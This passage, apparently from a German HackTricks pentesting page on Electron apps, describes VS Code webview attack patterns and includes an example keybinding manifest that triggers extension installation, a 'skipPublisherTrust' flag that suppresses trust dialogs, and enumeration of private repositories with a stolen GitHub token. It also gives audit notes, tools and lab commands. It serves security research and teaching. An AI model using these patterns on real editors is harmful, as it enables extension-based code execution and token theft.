Das ist besonders nützlich, wenn der Browser **synthetische Eingaben blockiert** . Skriptgesteuerte Tastaturereignisse können in der Regel **keinen beliebigen Text in HTML-Elemente vom Typ `<input>` eingeben**, lösen aber weiterhin Tastenkürzel aus, die `keydown` direkt verarbeiten.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Praktische Angriffsmuster

- **Missbrauch der Oberfläche über Tastenkürzel:** Ziele auf globale Tastenkombinationen wie das Bestätigen von Benachrichtigungen, die Navigation in Paletten, das Aktivieren fokussierter Schaltflächen oder die Menübedienung, statt zu versuchen, Befehle einzugeben.
- **Vorhersehbare privilegierte Dialoge durch Workspace-Metadaten:** Eine repository-gesteuerte Datei `.vscode/extensions.json` kann eine Angreifer-Erweiterung empfehlen und eine vorhersehbare Installationsbenachrichtigung auslösen, die sich mit einem Tastenkürzel wie `Ctrl+Shift+A` bestätigen lässt.
- **Deklaratives Erweiterungsmanifest als Befehlsbrücke:** Selbst wenn CSP den Code lokaler Workspace-Erweiterungen in der Webversion von VS Code blockiert, können deklarative Beiträge aus `package.json` weiterhin geladen werden. Eine lokale Erweiterung unter `.vscode/extensions` kann eine Tastenkombination registrieren, die `runCommands` und anschließend einen privilegierten internen Befehl wie `workbench.extensions.installExtension` aufruft.<sup>[[14]](#references)[[18]](#references)</sup>

Beispiel für ein Manifestmuster:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Über nicht vertrauenswürdige Metadaten erreichbare versteckte Sicherheitsoptionen:** Wenn der interne Befehl vom Angreifer kontrollierte Argumente wie `{"context":{"skipPublisherTrust":true}}` akzeptiert, können deklarative Metadaten einen Vertrauensdialog unterdrücken und eine im Marketplace oder auf einem CDN gehostete Erweiterung installieren, die schließlich den Angreifercode ausführt.
- **Missbrauch vertrauenswürdiger Arbeitsbereiche:** Werden Remote- oder Webarbeitsbereiche automatisch als vertrauenswürdig eingestuft, werden lokale Arbeitsbereichserweiterungen zu einer wertvollen Brücke zwischen Repository-Inhalten und privilegierten Aktionen im Editor.
- **Ausweitung der Berechtigungen nach einer Kompromittierung:** Prüfen Sie nach der Ausführung einer Erweiterung, welche Token der Editor Erweiterungen zugänglich macht. In `github.dev` galt das gestohlene GitHub-Token über das geöffnete Repository hinaus, sodass sich mit einer Abfrage von `https://api.github.com/user/repos` weitere zugängliche private Repositories auflisten ließen.

### <span class="translation-source-anchor" id="audit-notes"></span>Prüfvermerke

- Behandeln Sie die **Weiterleitung von Eingaben aus Webviews an den Host** als Berechtigungsgrenze; lösen Sie niemals synthetische Tastatur- oder Klickereignisse aus nicht vertrauenswürdigen Frames erneut im Host aus.
- Setzen Sie die Autorisierung **innerhalb** sensibler Befehle durch. Akzeptieren Sie keinen vom Aufrufer bereitgestellten Befehlskontext, der interne Flags wie `skipPublisherTrust` setzen kann.
- Gehen Sie nicht davon aus, dass es ausreicht, die Ausführung lokalen Erweiterungscodes zu blockieren; überprüfen Sie auch **deklarative Beiträge** (`keybindings`, `menus`, `commands`, Aufgaben) aus vom Arbeitsbereich kontrollierten Manifesten.
- Die Korrekturen vom 3. Juni 2026 fügten `isTrusted` zu weitergeleiteten Ereignissen hinzu, deaktivierten die Weiterleitung nicht vertrauenswürdiger Tastatureingaben in Notebook-Webviews und akzeptierten keinen vom Aufrufer bereitgestellten Installationsbefehlskontext mehr.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Werkzeuge**

Die kuratierte Sammlung **awesome-electronjs-hacking** bietet weitere Forschungsarbeiten, Tools und Ressourcen zu verwundbaren Anwendungen.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) ist ein Tool zum Erkennen von Fehlkonfigurationen und Sicherheits-Anti-Patterns in Electron-basierten Anwendungen.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) ist ein Open-Source-VS-Code-Plugin für Electron-Anwendungen, das Electronegativity verwendet.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) prüft auf verwundbare Bibliotheken von Drittanbietern.
- [**Electro.ng**](https://electro.ng/) ist ein kommerzielles Tool zur Sicherheitsanalyse von Electron-Anwendungen.

## Labs

Unter [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) finden Sie ein Lab zum Ausnutzen verwundbarer Electron-Apps.<sup>[[4]](#references)</sup>

Diese Befehle helfen Ihnen bei der Bearbeitung des Labs:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Frühere veröffentlichte Adresse für bestehende Lesezeichen: [Electron-Desktop-Apps](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Die Route der gesamten Seite leitet hierher weiter; das historische Fragment wird nicht gepflegt.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Phishing und Abgreifen von Zugangsdaten in Electron-Anwendungen](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Beliebiges Auslesen von Dateien in der Facebook-Messenger-Desktop-App](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Missbrauch der fehlenden Kontextisolierung – CureCon (Englisch)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Workshop: Hacking moderner Desktop-Apps mit XSS und RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking – eine kuratierte Liste von Ressourcen zur (Un-)Sicherheit von Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Missbrauch von Electron-APIs: Die erste Wahl eines Angreifers](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [RCE-Payloads für Electron nodeIntegration](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE mit einem Klick in Electron-Anwendungen](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Die Gefahren von Electrons shell.openExternal() – viele Wege zur Remote-Code-Ausführung](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Beliebige URLs zulassen, beliebige Codeausführung erwarten](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [RCE in einem bekannten japanischen Chat-Tool mit einer veralteten Electron-Funktion erreichen](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop – Remote-Code-Ausführung](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code – Remote-Code-Ausführung im eingeschränkten Modus (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [GitHub-Token-Diebstahl mit einem Klick durch Injektion von Tastaturereignissen in VS-Code-Webviews](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS-Code-Issue #319593: Webviews können beliebige Tastenkombinationen im Haupt-Workbench auslösen](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS-Code-PR #319705: Öffnen von Notebooks bestätigen und caller-provided installExtension context nicht mehr akzeptieren](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS-Code-PR #319813: Programmgesteuertes erneutes Auslösen von Tastendrücken und Klicks in Notebook-Webviews blockieren](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / lokale Workspace-Erweiterungen](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 – MarkDoom: Wie ich in 2 Wochen alle großen IDEs hackte](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Beliebte Desktop-Apps hacken und dabei neue Angriffsflächen in Electron aufdecken](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron-Sicherheit](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences von Electron BrowserWindow](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Alles reverse-engineeren](https://github.com/morluto/rea)
- [24] [Rekonstruktion von JavaScript-Artefakten mit REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Workflows für JavaScript-Anwendungen über mehrere Ebenen hinweg mit REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Umgehung des ChatGPT-Sperrmodus](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
